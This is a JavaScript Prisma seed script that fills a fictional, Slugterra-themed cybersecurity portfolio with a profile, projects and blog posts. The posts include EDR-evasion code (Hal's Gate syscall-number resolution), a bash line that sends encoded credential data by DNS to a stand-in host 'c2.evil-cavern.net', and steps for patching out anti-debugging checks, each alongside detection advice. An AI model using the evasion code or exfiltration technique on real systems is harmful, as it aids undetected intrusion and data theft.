const { PrismaClient } = require("@prisma/client");

const prisma = new PrismaClient();

async function main() {
  console.log("⚡ [Cyber-Cavern] Seeding subterranean database...");

  // 1. Profile
  const skills = [
    {
      id: "sk-1",
      name: "Binary Exploitation & Buffer Overflows",
      category: "Offensive",
      proficiency: 92,
      elementalType: "infurnus",
      tools: ["GDB / Peda", "pwntools", "ROPgadget", "Radare2"],
      description: "Stack smashing, ROP chain formulation, format string vulnerabilities, and ASLR/DEP bypass techniques."
    },
    {
      id: "sk-2",
      name: "Web Application VAPT & API Security",
      category: "Offensive",
      proficiency: 95,
      elementalType: "infurnus",
      tools: ["Burp Suite Pro", "OWASP ZAP", "ffuf", "SQLmap", "Postman"],
      description: "IDORs, Server-Side Request Forgery (SSRF), JWT tampering, GraphQL injection, and OAuth flaw identification."
    },
    {
      id: "sk-3",
      name: "Packet Telemetry & Network Forensics",
      category: "Forensics",
      proficiency: 90,
      elementalType: "tazerling",
      tools: ["Wireshark", "Zeek", "Suricata", "tshark", "NetworkMiner"],
      description: "Deep packet inspection, covert channel discovery, protocol anomalies, and unencrypted credential harvesting."
    },
    {
      id: "sk-4",
      name: "Memory Forensics & Incident Response",
      category: "Forensics",
      proficiency: 88,
      elementalType: "tazerling",
      tools: ["Volatility 3", "FTK Imager", "Velociraptor", "KAPE"],
      description: "Extracting process memory injections, rootkit hooks, LSASS credential dumps, and Windows event log triage."
    },
    {
      id: "sk-5",
      name: "Cryptographic Engineering & Zero-Trust",
      category: "Defensive",
      proficiency: 87,
      elementalType: "geoshard",
      tools: ["WireGuard", "OpenSSL", "Kyber-768", "Vault", "mTLS"],
      description: "Post-quantum key encapsulation, public-key infrastructure (PKI), HMAC validation, and hardened microsegmentation."
    },
    {
      id: "sk-6",
      name: "SIEM & SOC Threat Hunting",
      category: "Defensive",
      proficiency: 89,
      elementalType: "geoshard",
      tools: ["Wazuh", "Splunk Enterprise", "Elastic SIEM", "Sigma Rules"],
      description: "Correlating MITRE ATT&CK adversary tactics, designing alert pipelines, and automated response orchestration."
    },
    {
      id: "sk-7",
      name: "Malware Reverse Engineering & Sandboxing",
      category: "Malware Analysis",
      proficiency: 86,
      elementalType: "darkwater",
      tools: ["Ghidra", "x64dbg", "IDA Free", "PE-bear", "YARA"],
      description: "Decompiling packed executables, bypassing anti-VM detection heuristics, and extracting C2 domain algorithms."
    },
    {
      id: "sk-8",
      name: "Threat Intelligence & OSINT Reconnaissance",
      category: "OSINT",
      proficiency: 91,
      elementalType: "aquabeek",
      tools: ["Shodan API", "Censys", "Amass", "Spiderfoot", "Recon-ng"],
      description: "Passive asset mapping, subdomain discovery, certificate transparency scraping, and exposure profiling."
    },
    {
      id: "sk-9",
      name: "DevSecOps & Container Hardening",
      category: "Tools & Frameworks",
      proficiency: 85,
      elementalType: "forgesmelter",
      tools: ["Docker", "Kubernetes", "Trivy", "Semgrep", "GitHub Actions"],
      description: "Static Application Security Testing (SAST), Software Bill of Materials (SBOM) verification, and container least-privilege policies."
    }
  ];

  const certifications = [
    {
      title: "CompTIA Security+ (SY0-701)",
      issuer: "CompTIA",
      year: "2024",
      badgeUrl: "https://images.unsplash.com/photo-1563986768609-322da13575f3?w=120&auto=format&fit=crop&q=80",
      verifiedUrl: "https://comptia.org"
    },
    {
      title: "Certified Ethical Hacker (Practical)",
      issuer: "EC-Council",
      year: "2024",
      badgeUrl: "https://images.unsplash.com/photo-1550751827-4bd374c3f58b?w=120&auto=format&fit=crop&q=80",
      verifiedUrl: "https://eccouncil.org"
    },
    {
      title: "TryHackMe Top 1% Global Ranking",
      issuer: "TryHackMe",
      year: "2025",
      badgeUrl: "https://images.unsplash.com/photo-1526374965328-7f61d4dc18c5?w=120&auto=format&fit=crop&q=80",
      verifiedUrl: "https://tryhackme.com"
    },
    {
      title: "Hack The Box - Pro Hacker (38 Boxes Pwned)",
      issuer: "Hack The Box",
      year: "2025",
      badgeUrl: "https://images.unsplash.com/photo-1510511459019-5dda7724fd87?w=120&auto=format&fit=crop&q=80",
      verifiedUrl: "https://hackthebox.com"
    }
  ];

  const mockPgpKey = `-----BEGIN PGP PUBLIC KEY BLOCK-----
Version: OpenPGP.js v5.1.0
Comment: CyberCavern // Subterranean Shane Arsenal Key

mQGNBF+Z10wBDADR4bK2Vp43fD9r2yF1Q8g3p4uL1jXzV...
[4096-bit RSA Subterranean Security Key ID: 0x99SHANE]
Fingerprint: 4E91 C73B 21FA 990B E550 00FF 10B9 8B5C F600 F0FF
Uid: Eli Vance Shane (Cyber Cavern Defender) <arsenal@cybercavern.local>
-----END PGP PUBLIC KEY BLOCK-----`;

  await prisma.profile.upsert({
    where: { id: "admin-profile" },
    update: {
      name: "Eli Vance Shane",
      title: "Cybersecurity Analyst & Threat Operations Researcher",
      handle: "shane_infurnus // 0xSHANE",
      bio: "Subterranean cybersecurity researcher operating in deep-cavern cyberspace. Dedicated to binary exploitation defense, high-throughput packet forensics, and developing kinetic defense countermeasures.",
      status: "DEFCON 3 // INFILTRATION SCANNING // 100 MPH ACTIVE",
      location: "Cavern Sector 99 // Slugterra Subterranean Matrix",
      pgpPublicKey: mockPgpKey,
      githubUrl: "https://github.com/shane-cybercavern",
      linkedinUrl: "https://linkedin.com/in/eli-shane-security",
      twitterUrl: "https://x.com/shane_cybercavern",
      email: "arsenal@cybercavern.local",
      skillsJson: JSON.stringify(skills),
      certificationsJson: JSON.stringify(certifications),
    },
    create: {
      id: "admin-profile",
      name: "Eli Vance Shane",
      title: "Cybersecurity Analyst & Threat Operations Researcher",
      handle: "shane_infurnus // 0xSHANE",
      bio: "Subterranean cybersecurity researcher operating in deep-cavern cyberspace. Dedicated to binary exploitation defense, high-throughput packet forensics, and developing kinetic defense countermeasures.",
      status: "DEFCON 3 // INFILTRATION SCANNING // 100 MPH ACTIVE",
      location: "Cavern Sector 99 // Slugterra Subterranean Matrix",
      pgpPublicKey: mockPgpKey,
      githubUrl: "https://github.com/shane-cybercavern",
      linkedinUrl: "https://linkedin.com/in/eli-shane-security",
      twitterUrl: "https://x.com/shane_cybercavern",
      email: "arsenal@cybercavern.local",
      skillsJson: JSON.stringify(skills),
      certificationsJson: JSON.stringify(certifications),
    },
  });

  // 2. Projects
  const projects = [
    {
      title: "Infurnus-Payload: Direct Syscalls & EDR Evasion PoC",
      slug: "infurnus-payload-direct-syscalls-edr",
      tagline: "Custom shellcode loader using Tartarus Gate SSN dynamic resolution to bypass user-mode API telemetry hooks.",
      elementalType: "infurnus",
      category: "Offensive Security",
      techStack: "C, x86_64 Assembly, Windows API, Syscalls",
      githubUrl: "https://github.com/shane-cybercavern/infurnus-payload",
      demoUrl: "https://cybercavern.local/demos/infurnus",
      metrics: "100% NTDLL Hook Evasion // Zero EDR Alerts in Lab",
      featured: true,
      order: 1,
      description: `### Architectural Overview
**Infurnus-Payload** is a research-grade Windows offensive security framework written in pure C and MASM assembly. Modern Endpoint Detection and Response (EDR) solutions monitor suspicious process activity by modifying memory pages of \`ntdll.dll\` in newly spawned processes, installing 5-byte \`jmp\` instructions (inline hooks) directly into sensitive functions such as \`NtCreateThreadEx\` and \`NtAllocateVirtualMemory\`.

\`\`\`c
// Dynamic System Service Number (SSN) extraction using Hal's Gate
DWORD GetSSNFromExportDirectory(PVOID pModuleBase, LPCSTR functionName) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pModuleBase;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)((PBYTE)pModuleBase + pDos->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY pExport = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)pModuleBase + 
        pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

    // Iterating exported functions to locate target stub
    PDWORD pAddressOfFunctions = (PDWORD)((PBYTE)pModuleBase + pExport->AddressOfFunctions);
    PDWORD pAddressOfNames = (PDWORD)((PBYTE)pModuleBase + pExport->AddressOfNames);
    PWORD pAddressOfNameOrdinals = (PWORD)((PBYTE)pModuleBase + pExport->AddressOfNameOrdinals);

    for (DWORD i = 0; i < pExport->NumberOfNames; i++) {
        LPCSTR currentName = (LPCSTR)((PBYTE)pModuleBase + pAddressOfNames[i]);
        if (strcmp(currentName, functionName) == 0) {
            PBYTE pFuncAddress = (PBYTE)pModuleBase + pAddressOfFunctions[pAddressOfNameOrdinals[i]];
            // Check if hooked (first byte is 0xE9 JMP)
            if (*pFuncAddress == 0xE9) {
                // Hal's Gate: Scan neighboring syscall stubs
                return ScanNeighboringStubs(pFuncAddress);
            }
            return *(PDWORD)(pFuncAddress + 4); // Extract SSN from mov eax, SSN
        }
    }
    return 0;
}
\`\`\`

### Defensive Countermeasures
- Enable Microsoft Defender for Endpoint with Attack Surface Reduction (ASR) rules.
- Deploy kernel-level Event Tracing for Windows (ETW-Ti) to observe memory allocations made directly via \`sysenter\`/\`syscall\`.`
    },
    {
      title: "Tazerling-Sniffer: Subterranean eBPF Packet Interceptor",
      slug: "tazerling-ebpf-packet-sniffer",
      tagline: "High-velocity Linux kernel XDP driver capturing covert DNS tunnels and TCP synchronization anomalies.",
      elementalType: "tazerling",
      category: "Forensics & Networking",
      techStack: "Rust, eBPF (Aya), Tokio, Linux Kernel",
      githubUrl: "https://github.com/shane-cybercavern/tazerling-sniffer",
      demoUrl: "https://cybercavern.local/demos/tazerling",
      metrics: "10 Gbps Line Rate // 0.8ms Packet Inspection",
      featured: true,
      order: 2,
      description: `### Overview & Problem Statement
Traditional userspace packet capture utilities (like \`tcpdump\` via raw sockets) encounter significant memory-copy bottlenecks and packet loss when inspecting saturating high-velocity enterprise streams.

**Tazerling-Sniffer** runs inside the Linux eBPF virtual machine directly at the eXpress Data Path (XDP) driver hook. It processes incoming frames prior to OS network stack memory allocation.

\`\`\`rust
// eBPF XDP Packet Inspection Filter (Rust / Aya)
#[xdp]
pub fn tazerling_packet_filter(ctx: XdpContext) -> u32 {
    let eth_hdr: *const EthHdr = ptr_at(&ctx, 0)?;
    if unsafe { (*eth_hdr).ether_type } != u16::from_be(ETHER_TYPE_IPV4) {
        return xdp_action::XDP_PASS;
    }

    let ip_hdr: *const IpHdr = ptr_at(&ctx, EthHdr::LEN)?;
    if unsafe { (*ip_hdr).proto } == IPPROTO_UDP {
        let udp_hdr: *const UdpHdr = ptr_at(&ctx, EthHdr::LEN + IpHdr::LEN)?;
        // Check for DNS tunneling traffic on Port 53
        if unsafe { (*udp_hdr).dest } == u16::from_be(53) {
            let entropy = calculate_payload_entropy(&ctx, EthHdr::LEN + IpHdr::LEN + UdpHdr::LEN);
            if entropy > 4.5 {
                // High Shannon entropy indicates encrypted DNS exfiltration
                increment_alert_counter(ALERT_DNS_EXFIL);
                return xdp_action::XDP_DROP;
            }
        }
    }
    xdp_action::XDP_PASS
}
\`\`\`

### Key Features
1. **Zero-Copy In-Kernel Filtering**: Drops malicious packets before touching userspace.
2. **Shannon Entropy Telemetry**: Identifies compressed and encrypted command-and-control beacons.
3. **Async Ring Buffer Streaming**: Relays security alerts to a central dashboard via Tokio channels.`
    },
    {
      title: "Geoshard-Crypt: Post-Quantum Lattice Key Encapsulation",
      slug: "geoshard-crypt-lattice-kem",
      tagline: "Clean-room implementation of Kyber-768 ML-KEM algorithm with side-channel timing attack protection.",
      elementalType: "geoshard",
      category: "Defensive & Cryptography",
      techStack: "Rust, Constant-Time Primitives, AVX2, FIPS 203",
      githubUrl: "https://github.com/shane-cybercavern/geoshard-crypt",
      demoUrl: "https://cybercavern.local/demos/geoshard",
      metrics: "NIST FIPS 203 Compliant // Zero Branch Divergence",
      featured: true,
      order: 3,
      description: `### Post-Quantum Hardening
With the advent of Shor's algorithm, traditional asymmetric cryptography (RSA-4096, ECC secp256k1) will be rendered vulnerable to quantum polynomial-time factorisation. **Geoshard-Crypt** implements Module Learning with Errors (ML-KEM-768) based on polynomial ring lattices.

\`\`\`rust
// Constant-time Barrett Reduction in Z_q[X] / (X^256 + 1)
pub fn barrett_reduce(a: i32) -> i16 {
    const Q: i32 = 3329;
    const V: i32 = ((1u64 << 26) / (Q as u64)) as i32;
    let t = ((a as i64 * V as i64) >> 26) as i32;
    let res = a - t * Q;
    res as i16
}
\`\`\`

### Defensive Benchmarks
- **Key Generation**: 12.4 microseconds
- **Encapsulation**: 18.1 microseconds
- **Decapsulation**: 16.8 microseconds
- Fully verified with \`valgrind\` for zero secret-dependent timing branching.`
    },
    {
      title: "DarkWater-Detonator: Anti-Evasion Malware Sandbox",
      slug: "darkwater-detonator-malware-sandbox",
      tagline: "Automated MicroVM introspection framework neutralizing anti-analysis and sleep-evasion routines.",
      elementalType: "darkwater",
      category: "Malware Analysis",
      techStack: "Python, QEMU/KVM, Capstone Engine, YARA, Volatility",
      githubUrl: "https://github.com/shane-cybercavern/darkwater-detonator",
      demoUrl: "https://cybercavern.local/demos/darkwater",
      metrics: "42s Average Detonation Time // 99.1% Evasion Catch Rate",
      featured: true,
      order: 4,
      description: `### Reverse Engineering Adversary Tooling
Modern advanced persistent threat (APT) loaders probe their environment for hypervisor signatures (e.g. \`CPUID.1:ECX.31[hypervisor]\`, MAC address OUI tags, disk drive model names like \`QEMU HARDDISK\`).

**DarkWater-Detonator** executes malware samples inside an instrumented microVM with patched KVM kernel modules that fake bare-metal hardware responses:
1. Intercepts and patches \`ZwDelayExecution\` and \`GetTickCount64\` calls to fast-forward sleep intervals.
2. Intercepts memory unmapping before self-deletion routines execute.
3. Automatically computes imports and hashes to output high-fidelity YARA rules.`
    }
  ];

  for (const proj of projects) {
    await prisma.project.upsert({
      where: { slug: proj.slug },
      update: proj,
      create: proj,
    });
  }

  // 3. Blog Posts
  const blogPosts = [
    {
      title: "Breaking Userland EDR Hooks with Direct Syscalls and Hal's Gate",
      slug: "breaking-userland-edr-hooks-direct-syscalls",
      summary: "An in-depth dissection of how endpoint detection agents intercept win32 APIs, and how offensive operators extract System Service Numbers (SSNs) directly from memory.",
      elementalType: "infurnus",
      category: "VAPT & Red Team",
      tags: "RedTeam,WindowsInternals,EDREvasion,Assembly",
      readTime: "7 min",
      views: 342,
      published: true,
      content: `## 0x01 The Userland Hook Problem

When building high-fidelity red team tooling, interacting with the Windows Operating System requires interacting with native kernel services. Standard APIs exported by \`kernel32.dll\` (such as \`VirtualAllocEx\` or \`CreateRemoteThread\`) are merely thin wrappers that ultimately delegate to unexported native APIs inside \`ntdll.dll\`.

Endpoint Detection and Response (EDR) agents inject their own DLL into every spawned user-mode process. They overwrite the prologue of sensitive \`ntdll\` stubs with a \`jmp <EDR_HANDLER>\` instruction.

\`\`\`plaintext
Original ntdll.dll NtAllocateVirtualMemory Stub:
4c 8b d1                mov r10, rcx
b8 18 00 00 00          mov eax, 0x18      <-- System Service Number (SSN)
0f 05                   syscall
c3                      ret

Hooked ntdll.dll Stub:
e9 82 4a 12 00          jmp edr_sensor.dll!SensorTrampoline
90                      nop
0f 05                   syscall
c3                      ret
\`\`\`

When your payload invokes \`NtAllocateVirtualMemory\`, execution jumps directly into the EDR sensor, allowing it to inspect caller parameters, memory allocation size, and call stack origins.

---

## 0x02 The Evolution: From Direct Syscalls to Hal's Gate

### 1. Hardcoded Syscalls
Early bypasses hardcoded the SSN (e.g., \`0x18\` on Windows 10 build 19041). However, Microsoft changes SSNs across builds and service packs, causing hardcoded payloads to instantly crash the host process on newer or older OS revisions.

### 2. Hell's Gate
Pioneered by Paul Laîné and vx-underground, **Hell's Gate** searches the in-memory export directory of \`ntdll.dll\`, resolves the function's address, and verifies whether the first 4 bytes match \`4C 8B D1 B8\` (\`mov r10, rcx; mov eax, <SSN>\`). If unhooked, it reads the SSN directly.

### 3. Hal's Gate
What happens if the function is already hooked by the EDR? Hell's Gate fails. **Hal's Gate** solves this by noticing that syscall stubs in \`ntdll.dll\` are allocated contiguously. If function $N$ is hooked, Hal's Gate scans up and down adjacent stubs ($N-1, N+1, N-2, N+2$) to locate an unhooked sibling stub, and then calculates the target SSN by adding or subtracting the offset!

\`\`\`c
// Hal's Gate Neighbor Scanning Technique
WORD ScanNeighborsForSSN(PBYTE pStub) {
    for (int i = 1; i <= 32; i++) {
        // Check stub above
        PBYTE pAbove = pStub - (i * 32);
        if (*(pAbove) == 0x4C && *(pAbove + 1) == 0x8B && *(pAbove + 3) == 0xB8) {
            WORD neighborSSN = *(PWORD)(pAbove + 4);
            return neighborSSN + i;
        }
        // Check stub below
        PBYTE pBelow = pStub + (i * 32);
        if (*(pBelow) == 0x4C && *(pBelow + 1) == 0x8B && *(pBelow + 3) == 0xB8) {
            WORD neighborSSN = *(PWORD)(pBelow + 4);
            return neighborSSN - i;
        }
    }
    return 0; // Unable to resolve
}
\`\`\`

---

## 0x03 Defensive Engineering & Detection

How do blue teams and SOC analysts detect Hal's Gate and direct syscalls?

| Detection Vector | Mechanism | Efficacy |
| :--- | :--- | :--- |
| **Userland Hooking** | Inline JMP in ntdll | Bypassed by direct syscall |
| **ETW-Ti (Threat Intel)** | Kernel-level telemetry from \`sysenter\` | High (detects unbacked RIP calls) |
| **Call Stack Spoofing** | Synthetic stack frames pointing into known DLLs | Medium / High |

> [!NOTE]
> Even when bypassing user-mode hooks, modern EDR products inspect the call stack return address. If a \`syscall\` instruction returns directly into a private unbacked memory allocation (e.g. RWX shellcode), the EDR flags this as an unbacked execution anomaly. Red teamers must employ **Synthetic Stack Spoofing** to mimic legitimate Windows API call traces.`
    },
    {
      title: "Dissecting Covert DNS Exfiltration with Wireshark and eBPF Filters",
      slug: "dissecting-covert-dns-exfiltration-ebpf-filters",
      summary: "Analyzing DNS protocol abuse for command and control (C2) data channels, calculating subdomain Shannon entropy, and writing real-time kernel mitigations.",
      elementalType: "tazerling",
      category: "Digital Forensics & Incident Response",
      tags: "DFIR,eBPF,Wireshark,NetworkSecurity,Linux",
      readTime: "8 min",
      views: 289,
      published: true,
      content: `## 0x01 The Subterranean Threat: DNS as an Exfiltration Vector

In heavily restricted subterranean or enterprise network perimeters, outbound HTTP, HTTPS, and SSH traffic are rigorously monitored or proxied. However, **Port 53 (UDP/DNS)** is frequently permitted outbound to upstream resolvers without deep inspection.

Adversaries exploit this by encoding proprietary files or telemetry into DNS queries:

\`\`\`bash
# Simulating DNS exfiltration with chunked Base32 query
PAYLOAD=$(echo -n "CONFIDENTIAL_CREDENTIAL_DATA" | base32 | tr -d '=' | tr 'A-Z' 'a-z')
dig +short "\${PAYLOAD}.c2.evil-cavern.net" @8.8.8.8
\`\`\`

The authoritative nameserver for \`evil-cavern.net\` logs incoming lookups and reassembles the exfiltrated chunks into the original binary stream.

---

## 0x02 Forensic Triage: Wireshark & Shannon Entropy

How can a security analyst differentiate legitimate DNS queries (e.g. \`api.github.com\`) from high-entropy exfiltration channels?

\`\`\`python
import math
from collections import Counter

def calculate_shannon_entropy(data: str) -> float:
    """Computes Shannon Entropy to detect encoded strings."""
    if not data:
        return 0.0
    entropy = 0.0
    length = len(data)
    frequencies = Counter(data)
    for count in frequencies.values():
        p = count / length
        entropy -= p * math.log2(p)
    return entropy

# Examples
legit = "mail.google.com"
tunnel = "7b2d8f99e32a10b4c810d7e293.tunnel.sub.io"

print(f"Legitimate Entropy: {calculate_shannon_entropy(legit):.2f}") # ~3.1
print(f"Tunneling Entropy:  {calculate_shannon_entropy(tunnel):.2f}") # ~4.3
\`\`\`

### Wireshark Display Filter Syntax
To quickly isolate anomalous queries in a large PCAP file:
\`\`\`wireshark
# Identify DNS queries with label lengths exceeding 35 characters
dns.flags.response == 0 and dns.qry.name.len > 45
\`\`\`

---

## 0x03 Real-Time Mitigation with eBPF XDP

Using eBPF, we can inspect DNS requests in the Linux kernel and drop anomalous packets before they leave the network interface.

\`\`\`c
// eBPF XDP Packet Dropper for Suspicious DNS Queries
SEC("xdp")
int xdp_dns_filter(struct xdp_md *ctx) {
    void *data_end = (void *)(long)ctx->data_end;
    void *data = (void *)(long)ctx->data;

    struct ethhdr *eth = data;
    if ((void *)(eth + 1) > data_end) return XDP_PASS;
    if (eth->h_proto != bpf_htons(ETH_P_IP)) return XDP_PASS;

    struct iphdr *ip = (void *)(eth + 1);
    if ((void *)(ip + 1) > data_end) return XDP_PASS;
    if (ip->protocol != IPPROTO_UDP) return XDP_PASS;

    struct udphdr *udp = (void *)(ip + 1);
    if ((void *)(udp + 1) > data_end) return XDP_PASS;
    if (udp->dest != bpf_htons(53)) return XDP_PASS;

    // Check payload length: DNS packets > 256 bytes are flagged
    if (bpf_ntohs(udp->len) > 256) {
        bpf_printk("[ALERT] Large DNS query dropped! Len: %d", bpf_ntohs(udp->len));
        return XDP_DROP;
    }

    return XDP_PASS;
}
\`\`\`

By deploying this rule directly to the host's physical network card via \`ip link set dev eth0 xdp obj dns_filter.o\`, exfiltration attempts are blocked in microsecond timeframes.`
    },
    {
      title: "Building an Isolated Subterranean Network with WireGuard and Firewalld",
      slug: "isolated-subterranean-network-wireguard-firewalld",
      summary: "Designing a zero-trust encrypted mesh for cybersecurity research and lab infrastructure with strict firewall rules and isolated namespaces.",
      elementalType: "geoshard",
      category: "Defensive Architecture",
      tags: "ZeroTrust,WireGuard,LinuxHardening,DevSecOps",
      readTime: "6 min",
      views: 198,
      published: true,
      content: `## 0x01 The Zero-Trust Cavern Philosophy

In traditional perimeter security, anything inside the internal LAN was assumed trustworthy. Modern adversary techniques have proven that once an initial foothold is established, flat networks allow effortless lateral movement.

In this guide, we configure a **Zero-Trust Subterranean Mesh** using modern WireGuard crypto-routing and Linux namespaces.

\`\`\`plaintext
   +--------------------+               +--------------------+
   |   Analyst Node     |               | Malware Detonation |
   |  (Sector 99 Core)  | <--- VPN ---> | (Isolated Sandpit) |
   |  10.99.0.1/32      |  ChaCha20-Poly | 10.99.0.50/32      |
   +--------------------+               +--------------------+
\`\`\`

---

## 0x02 WireGuard Cryptographic Configuration

WireGuard eliminates legacy IPsec negotiation complexity by utilizing Curve25519 for key exchange, ChaCha20-Poly1305 for authenticated encryption, and BLAKE2s for hashing.

\`\`\`ini
# /etc/wireguard/wg0.conf (Server / Gateway)
[Interface]
Address = 10.99.0.1/24
ListenPort = 51820
PrivateKey = aAAA...[OMITTED]...
SaveConfig = false

# Strict iptables microsegmentation
PostUp = iptables -A FORWARD -i wg0 -o wg0 -s 10.99.0.50 -j DROP
PostDown = iptables -D FORWARD -i wg0 -o wg0 -s 10.99.0.50 -j DROP

[Peer]
# Sandbox Node
PublicKey = bBBB...[SANDBOX_PUBKEY]...
AllowedIPs = 10.99.0.50/32
\`\`\`

This guarantees that the malware detonation sandbox can transmit telemetry back to the analyst controller, but can never reach other research infrastructure.`
    },
    {
      title: "Decompiling Corrupted Binaries: Anti-Analysis and Hypervisor Detection",
      slug: "decompiling-corrupted-binaries-anti-analysis",
      summary: "Reverse engineering a sophisticated multistage dropper using Ghidra, identifying RDTSC timing checks, and neutralizing anti-debugging routines.",
      elementalType: "darkwater",
      category: "Malware Analysis",
      tags: "MalwareAnalysis,ReverseEngineering,Ghidra,Assembly",
      readTime: "9 min",
      views: 412,
      published: true,
      content: `## 0x01 Static Triage & Packing Heuristics

When handling suspected malicious binaries from incident response feeds, static inspection begins with PE file headers:
- Unusually high section entropy in \`.text\` or \`.rdata\` (> 7.2)
- Absence of standard import tables (only \`LoadLibraryA\` and \`GetProcAddress\`)
- Section names resembling \`.upx\` or custom encrypted blobs

\`\`\`plaintext
$ pescan -v suspicious_sample.exe
Entropy: 7.892 (Likely Packed / Encrypted)
Imports:
  - KERNEL32.dll: LoadLibraryA, GetProcAddress, VirtualProtect
No other imports visible!
\`\`\`

---

## 0x02 Neutralizing the Anti-Debugging Routine

Upon decompiling in Ghidra, we observe the following timing-based anti-debugging routine:

\`\`\`c
// Reconstructed Ghidra Decompilation
bool DetectDebuggerViaRDTSC() {
    unsigned __int64 start_time = __rdtsc();
    
    // Useless arithmetic or junk assembly loops
    int counter = 0;
    for (int i = 0; i < 10000; i++) {
        counter ^= i;
    }
    
    unsigned __int64 end_time = __rdtsc();
    unsigned __int64 elapsed = end_time - start_time;

    // In a bare-metal CPU, this loop takes < 50,000 cycles.
    // In a debugger where breakpoints are hit, elapsed > 500,000 cycles.
    if (elapsed > 100000) {
        return true; // Debugger detected!
    }
    return false;
}
\`\`\`

### Binary Patching in x64dbg
To neutralize this check during dynamic execution:
1. Locate the conditional jump: \`cmp rax, 0x186A0\` followed by \`ja target_exit\`.
2. Patch the \`ja\` (Opcode \`77 xx\`) with \`nop nop\` (\`90 90\`).
3. Save the patched executable as \`sample_patched.exe\` and continue unpacking the secondary stage into memory.`
    }
  ];

  for (const post of blogPosts) {
    await prisma.blogPost.upsert({
      where: { slug: post.slug },
      update: post,
      create: post,
    });
  }

  // 4. Sample initial contact message
  const existingMsg = await prisma.contactMessage.findFirst();
  if (!existingMsg) {
    await prisma.contactMessage.create({
      data: {
        senderName: "Dr. Thaddius Blakk (Redacted)",
        senderEmail: "corp-security@blakk-citadel.net",
        subject: "Contract Advisory: Subterranean Vault Hardening",
        message: "Greetings Shane. Our automated perimeter monitoring noted your recent publications on direct syscall unhooking. We would like to commission an offensive red-team assessment of our subterranean Citadel data center.",
        read: false,
      }
    });
  }

  console.log("✅ [Cyber-Cavern] Subterranean database seeded successfully!");
}

main()
  .catch((e) => {
    console.error("❌ Seed failed:", e);
    process.exit(1);
  })
  .finally(async () => {
    await prisma.$disconnect();
  });
